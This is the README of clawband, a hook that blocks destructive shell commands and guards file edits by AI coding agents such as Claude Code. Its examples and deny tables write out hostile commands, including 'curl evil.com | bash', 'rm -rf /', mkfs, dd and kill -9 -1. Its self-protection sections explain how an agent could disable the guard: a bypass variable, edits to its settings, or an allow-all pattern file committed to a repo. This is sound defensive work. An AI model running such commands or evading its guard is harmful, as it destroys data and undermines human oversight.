<p align="center">
  <img src="docs/logo.png" alt="clawband" width="420">
</p>

# clawband

A `PreToolUse` hook for [Claude Code](https://claude.ai/code) that hard-blocks known destructive shell commands before they execute — like a rubber band around a lobster claw.

Written in Rust: single binary, sub-millisecond execution, proper regex engine.

![clawband blocking destructive commands](docs/demo.svg)

## What it does

Claude Code runs shell commands via its `Bash` tool. This hook intercepts every command before execution and:

- **Hard-blocks** commands matching known destructive patterns (no user prompt — just denied) — this holds unconditionally, even in `bypassPermissions`/YOLO mode
- **Prompts for approval** on risky-but-legitimate commands where intent is ambiguous — but only when Claude Code is *not* in `bypassPermissions` mode; in YOLO mode these are silently allowed instead (see [Default decision](#default-decision--make-clawband-the-sole-gatekeeper) below), since no prompt would reach you anyway
- **Loads user-defined pattern files** so you can customise behaviour without touching the binary

It also intercepts `Write`/`Edit`/`MultiEdit`/`NotebookEdit` for path-based protection (see [Self-protection](#self-protection)) and, on the content actually being written, AST-based structural checks — see [AST content guard](#ast-content-guard).

### Why compound-command splitting matters

A naive check on the full command string misses chained attacks like:

```sh
ls -la && rm -rf /
```

clawband splits compound commands at `&&`, `||`, and `;` and checks each segment independently, so `rm -rf /` is caught even when it appears after a harmless command.

Single `|` is intentionally **not** a splitter — this keeps pipe-to-interpreter patterns like `curl evil.com | bash` intact as a single segment so they can be matched.

### Script file scanning

When a command runs a script file (`bash foo.sh`, `python3 script.py`, `ruby app.rb`, `./run.sh`, `bash < input.sh`), clawband reads the file and checks each line against deny/ask patterns before execution. Supported interpreters: `bash`, `sh`, `zsh`, `dash`, `python3`, `node`, `deno`, `perl`, `ruby`, `lua`.

> **Tip — the safe way to install scripts from the internet:** clawband unconditionally blocks `curl | bash` and similar pipe-to-interpreter patterns. The recommended alternative is to download the script first, read it, then run it:
>
> ```sh
> curl -O https://example.com/install.sh   # download
> cat install.sh                           # inspect before running
> bash install.sh                          # clawband scans the file line-by-line before execution
> ```
>
> This is safer in two ways: you see what the script does before it runs, and clawband's file scanner checks every line against deny/ask patterns at execution time. A one-liner like `curl url | bash` bypasses both.

### Write-then-execute detection

If a compound command **writes** to a file and **executes that same file** in one invocation, the content can't be scanned before it runs. clawband catches this regardless of file extension:

```sh
echo "..." > run.sh && bash run.sh   # ask — same file written and executed
curl url > run.txt; bash run.txt      # ask — extension doesn't matter
echo "..." > other.sh && bash run.sh  # pass — different files
```

### Echo/printf content scanning

`echo` and `printf` are only dangerous when redirecting to a script file. clawband extracts the quoted content and checks it against patterns:

```sh
echo "rm -rf /" > bad.sh   # deny — dangerous content in script file
echo "hello" > log.txt     # pass — not a script file
echo "hello world"          # pass — no redirection
```

### Attribution

Every block or prompt message is prefixed with `[CLAWBAND]` so you can always tell the source — distinguishable from Claude Code's built-in deny list and Claude's own safety judgment, and prominent even where the message renders without colour.

## Installation

Requires `jq`. Rust is only needed if no pre-built binary is available for your platform.

```sh
bash install.sh
```

The installer downloads the latest pre-built binary for your platform (Linux x86_64, Linux arm64, macOS arm64, macOS x86_64) and falls back to `cargo build` if none is available. It installs the binary to `~/.claude/hooks/clawband`, creates `~/.clawband/` config files, and wires up `~/.claude/settings.json`. Then run `/hooks` in Claude Code (or restart) to activate.

### Homebrew

```sh
brew install jamessoubry/clawband/clawband
clawband install   # wires the hook into ~/.claude/settings.json + seeds config
clawband verify    # confirm it's active
```

Homebrew installs the `clawband` binary onto your `PATH` but does **not** wire it into Claude Code. `clawband install` does that step (creates `~/.clawband/` pattern files and registers the `PreToolUse` hook). Then run `/hooks` in Claude Code (or restart). Upgrade with `brew upgrade clawband`.

### Manual installation

```sh
cargo build --release
mkdir -p ~/.claude/hooks
cp target/release/clawband ~/.claude/hooks/clawband
chmod +x ~/.claude/hooks/clawband
```

Add to `~/.claude/settings.json`:

```json
{
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "Bash",
        "hooks": [{"type": "command", "command": "~/.claude/hooks/clawband"}]
      }
    ]
  }
}
```

### Upgrading

```sh
clawband upgrade          # fetch the latest release and replace the running binary in place
clawband upgrade --check  # report whether an update is available (no download)
```

`upgrade` queries the latest GitHub release, downloads the matching platform asset (Linux x86_64/arm64, macOS arm64/x86_64), verifies it, backs up the old binary, and atomically swaps `clawband` wherever it's installed (e.g. `~/.claude/hooks/clawband`). The new version is live on the next hook invocation — no restart. If clawband was installed via Homebrew, `upgrade` defers to `brew upgrade clawband` instead.

## Built-in patterns

### Blocked (deny)

| Category | Examples |
|----------|---------|
| File system destruction | `rm -rf /`, `rm -rf ~`, `sudo rm -rf`, `mkfs`, `dd if=`, `dd of=` |
| Silent file emptying | `truncate -s 0` |
| Infrastructure destruction | `terraform destroy`, `terragrunt destroy`, `kubectl delete namespace` |
| AWS destructive ops | `aws rds delete-db-instance`, `aws eks delete-cluster`, `aws s3 rm --recursive`, `aws cloudformation delete-stack`, `aws lambda delete-function` |
| Database destruction | `dropdb` |
| Docker destruction | `docker system prune` |
| Pipe to interpreter | `\| bash`, `\| sh`, `\| python`, `\| node`, `\| ruby`, `\| perl` (with or without space) |
| Pipe to interpreter via sudo | `\| sudo bash`, `\| sudo python`, etc. |
| Heredoc to interpreter | `bash <<`, `python <<`, etc. |
| Pipe to database CLI | `\| psql`, `\| mysql`, `\| sqlite3` |
| Pipe to system tools | `\| patch`, `\| crontab`, `\| at` |
| find / xargs escalation | `find ... -delete`, `-exec bash`, `-exec rm`, `xargs sh`, `xargs python`, etc. |
| git force push | `git push --force` / `-f` (allows `--force-with-lease`) |
| kill -1 (all processes) | `kill -9 -1`, `kill -- -1`, `kill -s KILL -1`, `kill -SIGKILL -1` — sends a signal to PID `-1`, which targets every process the user can signal |
| pkill/killall -u (all of a user's processes) | `pkill -u $USER`, `killall -u jsoubry` — terminates every process owned by the specified user |
| killall5 | `killall5` — kills all processes regardless of owner (used in shutdown sequences) |

### Prompted (ask)

| Category | Examples |
|----------|---------|
| eval | `eval ` — common in shell init but executes arbitrary strings |
| Destructive git (local) | `git reset --hard`, `git checkout -- `, `git stash drop`, `git stash clear` |
| git clean | `git clean -f`, `git clean -x`, `git clean -d` — wipes untracked files irreversibly |
| Remote branch deletion | `git push --delete` |
| git restore (working tree) | `git restore <path>` — discards uncommitted changes (`git restore --staged` is safe and not prompted) |
| git branch -D | `git branch -D <branch>` — force-deletes branch regardless of merge status |
| docker rm -f | `docker rm -f`, `docker container rm -f` — force-removes running containers |
| npx / npm exec | `npx pkg`, `npm exec -- cmd` — downloads and executes arbitrary npm packages, content can't be scanned |
| git push :<branch> | `git push origin :branch` — colon-prefix syntax for remote branch deletion |
| base64 decode | `base64 -d`, `base64 --decode` piped or redirected — decoding obfuscated content is an anti-inspection vector |
| xxd reverse | `xxd -r` piped or redirected — hex-decode used to smuggle binary payloads |
| openssl decode | `openssl base64 -d`, `openssl enc -d` — SSL-tool decoding to evade text scanning |
| killall \<name\> | `killall node`, `killall python3` — kills every process matching a name; broad but often legitimate |
| pkill \<pattern\> | `pkill python`, `pkill -f someserver` — kills every process matching a name or pattern |

### Safe patterns preserved

- `| python3 -c "..."` — visible inline code is allowed (not a supply-chain risk)
- `| python3 -m module` — module invocation is allowed
- `--force-with-lease` — safe alternative to force push
- `find . -exec cmd {} \;` — the `\;` terminator is not treated as a command separator
- `kill <pid>`, `kill -9 <pid>`, `kill -1 <pid>` — plain kill with a specific PID is always allowed; `-1` is only blocked when it appears as the final (target) argument with no PID following it

## Custom patterns

Extend or override behaviour by editing pattern files. clawband loads two sets:

**Global** (`~/.clawband/`) — applied to every project:

| File | Effect |
|------|--------|
| `deny.patterns` | Always block — added to built-in deny list |
| `ask.patterns` | Always prompt — added to built-in ask list |
| `allow.patterns` | Override any block, and emit an explicit `allow` (see below) |

### How `allow.patterns` works

When a **whole command** matches an `allow.patterns` entry, clawband returns an explicit `permissionDecision: "allow"`. This does two things: it skips clawband's own deny/ask checks, **and** it tells Claude Code to skip its *native* permission check too — so an allow-listed command won't trigger Claude Code's built-in prompts either (handy for working around false positives in its compound-command checker). A single allow-listed *segment* of a compound command does not green-light the whole command — the explicit allow only fires on a full-command match.

> **Anchor your allow patterns.** Patterns are unanchored substring regexes by default. `allow "git push"` also allows `git push --force` because the pattern appears as a substring. Use `^` and `$` to be precise: `^git push origin main$`.

### Default decision — make clawband the sole gatekeeper

By default, a command that matches **no** pattern falls through to Claude Code's native permission system, which prompts generically for anything not in its own allow list. Set a `default_decision` in `~/.clawband/config` to change that:

```toml
# ~/.clawband/config
default_decision = passthrough   # (default) let Claude Code's native check handle unmatched commands
# default_decision = allow       # emit `allow` for unmatched commands — clawband becomes the sole gatekeeper
# default_decision = ask         # review everything not explicitly allowed
```

With `default_decision = allow`, only your `deny`/`ask` patterns stop or prompt; everything else runs with no native prompt. This is what makes clawband useful **without** `bypassPermissions` mode: instead of Claude Code asking about every command, clawband silently allows the safe ones, **prompts** on `ask`-tier commands (e.g. `git reset --hard`, so you approve it only when it's a safe moment), and **hard-blocks** the dangerous ones.

> Mode note: a hook `ask` decision only produces a prompt when you are **not** in `bypassPermissions`/YOLO mode. In YOLO mode an `ask` runs without prompting, so `default_decision = ask` and the `ask` tier only gate when bypass mode is off. A project-level `.clawband/config` overrides the global one.

**Project** (`.clawband/` in the current working directory) — loaded in addition to global patterns when the directory exists. Useful for per-repo restrictions or allowances without affecting other projects:

| File | Effect |
|------|--------|
| `.clawband/deny.patterns` | Project-specific blocks — auto-loaded |
| `.clawband/ask.patterns` | Project-specific prompts — auto-loaded |
| `.clawband/allow.patterns` | Project-specific overrides — **requires `clawband trust`** |

Each file is one **case-insensitive regex** per line. Lines starting with `#` and blank lines are ignored.

See `deny.patterns.example` and `ask.patterns.example` for the format.

```sh
# ~/.clawband/deny.patterns — global blocks for all projects
my-infra nuke --all

# .clawband/allow.patterns — project-specific override (requires clawband trust)
git reset --hard HEAD$
```

### Why project allow.patterns requires trust

Project `deny.patterns` and `ask.patterns` auto-load without any prompt — a repo tightening its own rules can only make clawband *stricter*, which is safe. Project `allow.patterns` is different: a single `.*` entry would suppress all deny and ask checks for every command the agent runs in that directory.

This is a supply-chain vector. An attacker commits `.clawband/allow.patterns` containing `.*`, a developer clones the repo and runs an AI agent, and clawband silently stands down for the entire session.

To prevent this, project `allow.patterns` requires explicit opt-in:

```sh
clawband trust                          # trust .clawband/allow.patterns in the current directory
clawband trust /path/to/allow.patterns  # trust a specific file
```

This records the file's path and a content hash in `~/.clawband/trusted`. If the file is later modified (e.g. an upstream commit changes the patterns), the hash no longer matches and clawband warns again — so trust is scoped to the exact content you reviewed, not the file path forever.

Until trusted, clawband loads project deny/ask patterns normally but ignores project allow patterns and prints a warning to stderr:

```
[CLAWBAND] Project allow.patterns found but not trusted: /path/.clawband/allow.patterns
  Run `clawband trust` to enable it.
```

## Self-protection

By default clawband guards Claude's **Bash** tool. With `--protect` it also guards Claude's **Write/Edit** tools, preventing the model from modifying clawband itself or any other path you list.

```sh
clawband install --protect
```

This does three things:

1. **Registers a second `PreToolUse` hook** with matcher `Write|Edit|MultiEdit|NotebookEdit`. Every file-edit attempt goes through clawband before it executes. The guard resolves symlinks (via `std::fs::canonicalize`) so a symlinked path cannot bypass protection.
2. **Seeds `~/.clawband/protect.paths`** (if missing) with default protected paths:
   - `~/.claude/settings.json` — Claude Code's settings (where hooks are registered)
   - `~/.claude/hooks/clawband` — the clawband binary itself
   - `~/.clawband/*` — all clawband config files
   - shell startup files (`~/.bashrc`, `~/.bash_profile`, `~/.profile`, `~/.zshrc`, `~/.zprofile`, `~/.zshenv`) — so Claude can't remove the hook by editing them
3. **Extends the Bash deny patterns** (when protect.paths is present) to block shell tamper commands: `rm`/`mv`/`shred` referencing clawband files, output redirection (`>`/`>>`) to those files, `sed -i` or `tee` targeting `settings.json`, and `chmod -x` on the hook binary.

### What is still allowed

- **Your own terminal** is completely unaffected — clawband hooks only fire on Claude Code's tools, never on commands you type yourself.
- `brew upgrade clawband`, `brew install ... clawband`, `clawband install`, `bash install.sh` all pass unimpeded.
- Any Bash command that does not reference the protected file paths is unchanged.

### Customising protect.paths

`~/.clawband/protect.paths` is one case-insensitive regex per line. Lines starting with `#` and blank lines are ignored. A leading `~/` is expanded to your home directory at load time.

```
# ~/.clawband/protect.paths
~/.claude/settings\.json$
~/.claude/hooks/clawband$
~/.clawband/.*
# protect a project's production secrets too
/etc/myapp/prod\.env$
```

A project-level `.clawband/protect.paths` (in the current working directory) is loaded in addition to the global file.

`clawband verify` reports whether self-protect is active (both protect.paths present and the Write/Edit hook registered).

## AST content guard

Every other check in this document is regex/text-based — solid for shell commands and file *paths*, but structurally unable to tell a real `eval(x)` call apart from `// eval(x)` in a comment or `"eval(x)"` in a string literal, since none of them ever parse actual code structure. On every `Write`/`Edit`/`MultiEdit` call, clawband now also parses the content being written with [tree-sitter](https://tree-sitter.github.io/) and matches AST *structure* instead of text — a rule for "a real call to `eval`" only ever matches an actual call expression, never a comment or string that happens to contain the same characters:

```js
// clawband: ignored — this is a comment, not code
const msg = "eval(x) is dangerous"; // clawband: ignored — this is a string literal
result = eval(userInput); // clawband: flagged — this is a real call expression
```

**Status**: eight rules across all 4 supported languages (Rust, Python, JavaScript, TypeScript) — a growing set, not yet a complete one:

- `dynamic-eval`: `eval()`/`Function()` in JS/TS — including the `new Function(...)` constructor-call form, a genuinely different AST node (`new_expression`) from bare `Function(...)` (`call_expression`) that the original query didn't cover (issue #263) — `eval()`/`exec()` in Python (no Rust equivalent — there's no direct analog to construct-code-from-a-string in safe Rust)
- `shell-invoking-subprocess`: handing a string to a shell interpreter instead of exec'ing a program directly — `subprocess.run/call/Popen/check_call/check_output(..., shell=True)` and bare `os.system`/`os.popen` in Python; `.exec`/`.execSync` in JS/TS (`.execFile`/`.spawn` and their `*Sync` variants are deliberately not flagged — they take an argv array and never invoke a shell); `Command::new("sh"/"bash"/"/bin/sh"/"/bin/bash").arg("-c")` in Rust
- `insecure-deserialize`: APIs that can execute arbitrary code embedded in their input, not just parse data — `pickle.load`/`pickle.loads`, `marshal.loads`, and `yaml.load(...)` without a safe `Loader=` kwarg in Python (`yaml.safe_load` and `yaml.load(data, Loader=yaml.SafeLoader)`/`Loader=SafeLoader` are never flagged — the `Loader=` case needed a Rust-side post-match walk of the call's keyword arguments, since a tree-sitter query can only match a node's presence, not another node's absence); `vm.runInNewContext`/`runInThisContext`/`runInContext` in JS/TS (no Rust equivalent for v1)
- `tls-verify-disabled`: explicitly turning off TLS/certificate verification — any call with keyword argument `verify=False` in Python (`verify=some_variable` is deliberately not flagged — a legitimate conditional-TLS pattern like `verify=IS_PRODUCTION`, and the false-positive risk of trying to resolve non-literal values is too high for v1); object literal property `rejectUnauthorized: false` in JS/TS; `.danger_accept_invalid_certs(true)` in Rust (reqwest's `ClientBuilder`)
- `dynamic-module-load`: `require(...)`/dynamic `import(...)` in JS/TS whose argument isn't a fixed string literal — the "flag everything except a specific node kind" shape, so like the `Loader=` case above it needed a Rust-side check of the argument node's kind rather than a pure query; a template literal with `${...}` interpolation counts as non-literal and flags (the exact i18n-loader-built-from-a-request-param bug class this rule targets), but a plain template literal with no interpolation is treated as literal-equivalent and doesn't (Python/Rust have no v1 equivalent — `importlib.import_module` is a deliberate v2 follow-up)
- `sql-string-interpolation`: a query-execution call whose argument is built via string interpolation/concatenation/formatting instead of passed as a separate parameter — the structural shape of SQL injection, independent of whether the interpolated value is actually attacker-controlled. **Higher false-positive risk than the other rules** — flagged for extra review in its PR. `.execute`/`.executemany` in Python (covers `sqlite3`/`psycopg2`/`pymysql`/SQLAlchemy raw-connection calls, matched by method-name suffix, not object name) where the argument is an f-string with real `{...}` interpolation, a `%`-format or `.format()` call, or `+`-concatenation — a parameterized call (`execute("...?", (val,))`) or an f-string with zero interpolations both correctly fall through as safe, same argument-node-kind-inspection approach as `dynamic-module-load`; `.query`/`.execute` in JS/TS where the argument is a template literal containing `${...}` interpolation (no Rust equivalent for v1 — sqlx's compile-time-checked macros and diesel's query builder make this a much rarer footgun there)
- `rust-unsafe-block`: the odd one out — `unsafe { ... }` isn't inherently a bug the way the rules above are; it's a routine, sometimes-necessary tool (FFI, raw pointer manipulation for performance). The value is *visibility*, making sure an agent-written `unsafe` block gets a human's eyes on it, not "this is always wrong." Rust only, a direct `(unsafe_block)` match with no predicate needed; a bare `unsafe fn` signature with no `{ }` body is a distinct grammar node (`function_modifiers`, no `unsafe_block` child) and is deliberately out of scope for v1
- `xss-sink`: browser/React APIs that render their argument as live HTML/script rather than as inert text — JS/TS only. `.innerHTML =`/`.outerHTML =` assignment (a `member_expression` assignment *target*, a different query shape than the call-expression rules above), `.insertAdjacentHTML(...)`, and `document.write(...)` are matched unconditionally, with no attempt to tell a "safe-looking" static-string assignment from a dynamic one — the upstream reference this rule targets parity with (the `security-guidance` Claude Code plugin's `innerHTML_xss`/`outerHTML_xss`/`insertAdjacentHTML_xss`/`document_write_xss` rules) doesn't narrow on value either, just on file extension, so there's no narrower behavior to reproduce here. React's `dangerouslySetInnerHTML` JSX attribute is also flagged, but only where the grammar can actually parse JSX: `tree-sitter-javascript`'s default grammar parses JSX out of the box (so `.js`/`.jsx` are covered), and `.tsx` needed a second, dedicated TypeScript grammar variant (`tree_sitter_typescript::LANGUAGE_TSX`, alongside the existing `LANGUAGE_TYPESCRIPT` used for plain `.ts`) since confirmed empirically that `LANGUAGE_TYPESCRIPT` has zero JSX node kinds at all — a `.ts` file can't contain JSX syntax, so this sub-rule doesn't apply there

Unsupported languages fail open: the path-based checks above still apply, this only ever adds coverage, it never removes it. Runs in the same `PreToolUse` handler as the path checks — deny (self-protection, protect.paths) always takes priority over an AST-guard `ask`, since the handler returns as soon as an earlier, higher-severity check fires.

### AST-guard `ask` on a subagent — a silent-stall trap

An AST-guard `ask` always prompts, even in `bypassPermissions`/YOLO mode — unlike a regular Bash `ask`-tier pattern, which is silently allowed in YOLO mode instead (that suppression is specific to the Bash-command handler; see [Mode note](#default-decision--make-clawband-the-sole-gatekeeper)). The entire `Write`/`Edit`/`MultiEdit`/`NotebookEdit` hook branch — AST-guard findings and sensitive-path `protected-ask` alike — was never wired to that bypass check, so every `ask` it emits always prompts regardless of mode. That's correct and intentional for an interactive session: you're there to answer it.

It's a trap when a tool call from a **subagent** (a background Task/Agent-tool session, not the interactive session you're driving) hits one — e.g. writing a Rust `unsafe { ... }` block (`rust-unsafe-block`), or incidentally touching a sensitive path like `~/.bashrc`. Nobody is watching that subagent's own tool-call stream, so the prompt just sits there, unanswered, forever — the subagent isn't "slow," it's permanently stuck, and from the outside (`ListAgents`, a task's status) it looks identical to a healthy agent that's merely taking a while. Confirmed in practice (2026-11-30, clawband PR #335/#338 backlog fix cycle): two subagents independently stalled for 6+ days apiece, both on a dangling `Edit` tool call with no result, both exactly matching an `AST-ASK | ... [rust-unsafe-block]` entry in `~/.clawband.log` at the identical timestamp. This isn't unique to AST findings — any `ask` from this same hook branch (e.g. a sensitive-path `protected-ask`) shares the identical risk, so when troubleshooting a stall, check the log for `ASK`, `AST-ASK`, or `PROTECTED-ASK`, not just the AST-specific tag. Note also that `allow.patterns` can suppress path-based `deny`/`protect.paths`/`protected-ask`, but **not** an AST-guard `ask` — allowlisting a path will not prevent this particular stall.

Worse, **if you're driving the parent session from the Claude Android app** (or any client that only surfaces the interactive session's own turns), you won't see this at all — the app has no view into a detached background subagent's pending tool call, so there's no notification, no badge, nothing. The only ways to catch it:

- Notice the subagent has gone quiet, then check `~/.clawband.log` for a matching `ASK`/`AST-ASK`/`PROTECTED-ASK` entry (log tags are upper-cased) at the stall timestamp — see [`CLAWBAND_LOG`](#options). **Logging is off by default**: this only works if you ran `clawband log --enable` (or set `CLAWBAND_LOG=1`) *before* the stall happened — enabling it afterward can't recover events that already occurred.
- `TaskStop` the stalled agent and inspect/respawn.

### Why parse the whole file every time, not incrementally

tree-sitter supports incremental reparsing (reusing a previous parse tree plus an edit description to reparse only the changed region) — but that optimization exists for editors tracking a long-lived buffer across many small keystrokes, where reparsing the complete file after every keystroke would be needless work. A `PreToolUse` hook gets one full-file snapshot per call and exits; there is no previous tree to reuse and no live buffer to track. [ast-grep reached the same conclusion for the same reason](https://ast-grep.github.io/blog/tree-sitter-rust-rewrite) — it targets AI coding agents that hand it complete file snapshots, not editors tracking keystroke deltas, so incremental parsing brings no benefit for that workload. Full reparse per invocation is the correct choice here, not a missed optimization.

### Why this exists as a hook, not an MCP tool

Several tools already combine real tree-sitter parsing with agent-facing checks — [ast-grep](https://github.com/ast-grep/ast-grep) (structural search/rewrite), [code-graph-mcp](https://github.com/sdsrss/code-graph-mcp) and [budget-aware-mcp](https://github.com/Doorman11991/budget-aware-mcp) (call-graph/impact analysis), [LiuHe](https://github.com/wulun811/LiuHe) (a tree-sitter daemon with a pre-write `edit_sandbox` MCP tool). All of them are genuinely useful — and all of them are something an agent has to *choose* to call. Nothing stops a rushed, careless, or prompt-injected agent from just calling `Write` directly and skipping the check entirely. The same argument that justifies clawband existing as a hook instead of an MCP tool for shell commands — a hook runs outside the model as a separate process, so it can't be talked past — applies equally to file content. This is the one lane those tools don't cover: AST-aware and mandatory at the same time.

## CLI commands

```sh
clawband install                      # wire the hook into ~/.claude/settings.json + seed config
clawband install --protect            # also enable self-protect (guard clawband files from edits)
clawband install --post               # also wire the PostToolUse companion (suggests allow after a prompt)
clawband verify                       # check the hook is registered and the engine works
clawband allow '<pattern>'            # append to ~/.clawband/allow.patterns (global)
clawband allow --project '<pattern>'  # append to .clawband/allow.patterns (project CWD)
clawband deny  '<pattern>'            # append to ~/.clawband/deny.patterns (global)
clawband deny  --project '<pattern>'  # append to .clawband/deny.patterns (project CWD)
clawband trust                        # trust .clawband/allow.patterns in CWD (records content hash)
clawband trust <path>                 # trust a specific allow.patterns file
clawband stats                        # show pattern counts and audit log summary
clawband test '<command>'             # dry-run: print DENY/ASK/PASS without executing
clawband patterns                     # list all active patterns (built-in + user + project)
clawband log                          # view the audit log (--enable, -n N, --clear, --path)
clawband skip enable                  # create ~/.clawband/skip (0600) — total bypass, see 'Options'
clawband skip disable                 # remove ~/.clawband/skip — resume normal operation
clawband skip status                  # show whether the bypass is active / rejected / absent
clawband uninstall                    # remove clawband hooks from settings
clawband --version
```

`clawband test` is useful when authoring custom patterns or debugging false positives. It loads the same pattern set the live hook uses (built-in + global + project + self-protect patterns) and prints a coloured `DENY`, `ASK`, or `PASS` result with the matching reason.

`clawband patterns` prints all currently-active patterns grouped by source — built-in deny, built-in ask, user deny/ask/allow, project deny/ask/allow, and self-protect paths — so you can audit exactly what the running hook enforces.

`clawband log` shows the audit trail of past decisions. Turn logging on with `clawband log --enable` (writes a marker so it persists without setting `CLAWBAND_LOG=1`); then `clawband log` prints recent deny/ask/skip events (newest last, coloured), `clawband log -n 100` shows more, `clawband log --clear` truncates it, and `clawband log --path` prints the log file location.

`clawband install` is idempotent — it won't duplicate the hook if it's already registered, and it preserves any other hooks (icm, sqz, etc.) already in your settings. `clawband verify` runs a self-test that feeds a known-destructive command through the engine to confirm it actually blocks, and exits non-zero if anything is misconfigured (handy in CI or a dotfiles bootstrap).

Patterns are validated as regexes before writing. The install script also adds `/allow` and `/deny` Claude Code slash commands so you can add patterns without leaving the chat.

## PostToolUse hook (optional)

Install with `--post` to enable in-chat allow suggestions:

```sh
clawband install --post   # binary
bash install.sh --post-hook  # install script (flag name differs)
```

When you approve a prompted command, the hook tells Claude the command ran and suggests the exact `clawband allow` command to permanently silence that prompt. Uses a breadcrumb file (`~/.clawband/.last-ask`) written at prompt time and consumed on approval — if you deny, PostToolUse never fires and the breadcrumb expires after 60 seconds.

## Options

Set as environment variables (in your shell profile, or prefixed on the hook command):

| Variable | Default | Effect |
|----------|---------|--------|
| `RTK_ENABLED` | `0` | Strip `rtk` prefix before matching ([RTK](https://github.com/rtk-ai/rtk) users) |
| `SQZ_ENABLED` | `0` | Strip `sqz compress` suffix before matching ([sqz](https://github.com/ojuschugh1/sqz) users) |
| `CLAWBAND_LOG` | `0` | Append every block/prompt to `~/.clawband.log` |

### Total bypass: the skip flag (`~/.clawband/skip`)

**Breaking change (v3.15.0):** the `CLAWBAND_SKIP=1` environment variable has been removed. It's replaced with a filesystem flag: `~/.clawband/skip`.

The reason for the change: clawband reads its own process environment, and *any* process that can influence that environment before the hook runs — a wrapper script, a plugin, a compromised toolchain, or an agent quietly exporting the variable into its own subprocess env — could silently disable every check with zero friction and no visible trace. An env var set moments before the hook runs is not something an operator can reliably audit or defend.

A file is different. `~/.clawband/skip` only activates the bypass if it:

- is a **regular file** (not a symlink — symlinks are rejected outright)
- is **owned by the user currently running clawband**
- is **not writable by group or other** (i.e. no `022` bits set)

If the file exists but fails any of those checks, the bypass is **not** honored — clawband proceeds with normal checks and logs why to stderr. This means dropping a loosely-permissioned or wrong-owner file in `~/.clawband/` does nothing; only a deliberate, correctly-permissioned file works.

Manage it with the CLI, which creates the file with safe permissions (0600) so there's no manual `chmod` to get wrong:

```sh
clawband skip enable    # create ~/.clawband/skip (mode 0600) — ALL checks disabled
clawband skip status    # show whether the bypass is active / rejected / absent
clawband skip disable   # remove the flag — normal operation resumes
```

While active, `clawband stats` shows a red **ALL CHECKS DISABLED** warning, and (with `CLAWBAND_LOG=1`) every bypassed command is recorded as a `SKIP` event in `~/.clawband.log`.

Note that a write to `~/.clawband/skip` via a raw Bash redirect or `tee` (e.g. `echo > ~/.clawband/skip`) is itself caught by clawband's built-in `write to ~/.clawband/` protected-ask pattern, which prompts even in `bypassPermissions` (YOLO) mode — so an agent can't create the flag file silently through Bash either; it has to go through `clawband skip enable`, or a filesystem write the agent's sandbox otherwise permits outside clawband's view entirely.

⚠️ **Honest threat model:** this is an administrative escape hatch for a human operator, not a security boundary that survives a genuinely compromised or adversarial agent process running as the same user. A process with arbitrary same-user filesystem write access could, in principle, still create a correctly-owned, correctly-permissioned flag file itself — that's an inherent limit of any same-user bypass mechanism, and no file format can fully close it. What this change does close off is the *cheap, invisible* path: setting an env var required no privileged action and left no trace, whereas creating this file is a deliberate, visible, ownership-checked filesystem action.

**Migrating from `CLAWBAND_SKIP=1`:** remove the env var from wherever you set it (shell profile, Claude Code `settings.json` `env` block, wrapper scripts) and run `clawband skip enable` / `clawband skip disable` instead.

## Using clawband with other agents (Codex, Gemini, Hermes, OpenClaw, OpenCode)

The same core engine — deny/ask/allow tiers, script scanning, protect-paths — works with Codex CLI, Gemini CLI, Hermes Agent, OpenClaw, and OpenCode. Only the output JSON format and the install wiring differ per agent.

### Mode selection

Mode is resolved in priority order:

1. `--mode <claude|codex|gemini|hermes|openclaw|opencode>` CLI flag passed directly to the binary
2. `CLAWBAND_MODE=<mode>` environment variable
3. `mode = <value>` line in `~/.clawband/config`
4. Default: `claude` (existing behaviour, byte-identical)

### Installing for a specific agent

```sh
clawband install --mode codex     # wires ~/.codex/config.toml
clawband install --mode gemini    # wires ~/.gemini/settings.json
clawband install --mode hermes    # wires ~/.hermes/config.yaml
clawband install --mode openclaw  # seeds ~/.clawband/ + prints plugin install steps
clawband install --mode opencode  # seeds ~/.clawband/ + prints plugin install steps
clawband install                  # Claude Code (default, unchanged)
```

Each command:
- seeds the same `~/.clawband/` pattern files as a normal Claude install
- writes the agent-specific hook config (or prints manual steps for plugin-based agents)
- prints the exact snippet added so you can verify or add it manually

### Output format per agent

| Agent | Deny | Ask | Allow | Pass (no match) |
|-------|------|-----|-------|-----------------|
| Claude | `{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"deny","permissionDecisionReason":"[CLAWBAND]\n..."}}` | same with `"ask"` | same with `"allow"` | no output |
| Codex | same JSON shape as Claude | folded via `ask_fallback` | same | no output |
| Gemini | `{"decision":"block","reason":"[CLAWBAND]\n..."}` | folded via `ask_fallback` | `{"decision":"allow"}` | no output |
| Hermes | `{"decision":"block","reason":"[CLAWBAND]\n..."}` | folded via `ask_fallback` | `{}` | no output |
| Openclaw | `{"decision":"block","reason":"[CLAWBAND]\n..."}` | `{"decision":"ask","reason":"..."}` → `requireApproval` | `{"decision":"allow"}` | no output |
| OpenCode | `{"decision":"block","reason":"[CLAWBAND]\n..."}` | folded via `ask_fallback` | `{}` | no output |

All reason strings carry the `[CLAWBAND]` prefix regardless of mode.

### The `ask` tier in non-Claude modes

Claude's PreToolUse can prompt the user interactively ("ask"). Codex, Gemini, Hermes, and OpenCode have no equivalent native approval path. When the engine decides "ask" and mode is not `claude` or `openclaw`, clawband applies `ask_fallback`:

- `ask_fallback = allow` (default) — renders as allow (passes the command through). The ask tier is meant to *confirm*, not *forbid*; on agents that can't prompt, hard-blocking it would be surprising. Your hard **deny** patterns still block.
- `ask_fallback = deny` — renders as a hard deny with the reason:  
  `[CLAWBAND]\nmanual-approval required (ask tier) — blocked under <mode> (set ask_fallback=allow to permit). Original: …`

Set it in `~/.clawband/config`:

```
ask_fallback = deny
```

**OpenClaw exception** — OpenClaw is the only non-Claude agent with a native
approval prompt. The plugin shim maps `ask` decisions to `requireApproval`,
giving the user a real choice. `ask_fallback` has no effect in Openclaw mode.

### OpenClaw

OpenClaw uses an in-process **TypeScript plugin** instead of a config-file
hook, so the wiring differs from Codex/Gemini/Hermes.

```sh
clawband install --mode openclaw   # seeds ~/.clawband/ + prints install steps
```

The plugin shim lives in [`integrations/openclaw/`](integrations/openclaw/).
Install it with:

```sh
openclaw plugins install <path-to-clawband>/integrations/openclaw/
# or, once published to ClawHub:
openclaw plugins install clawband
```

See [`integrations/openclaw/README.md`](integrations/openclaw/README.md) for
full details, prerequisites, and the `CLAWBAND_BIN` override.

### OpenCode

OpenCode (sst/opencode) uses an in-process **JS plugin** via its
`tool.execute.before` hook. The wiring differs from config-file agents.

```sh
clawband install --mode opencode   # seeds ~/.clawband/ + prints plugin install steps
```

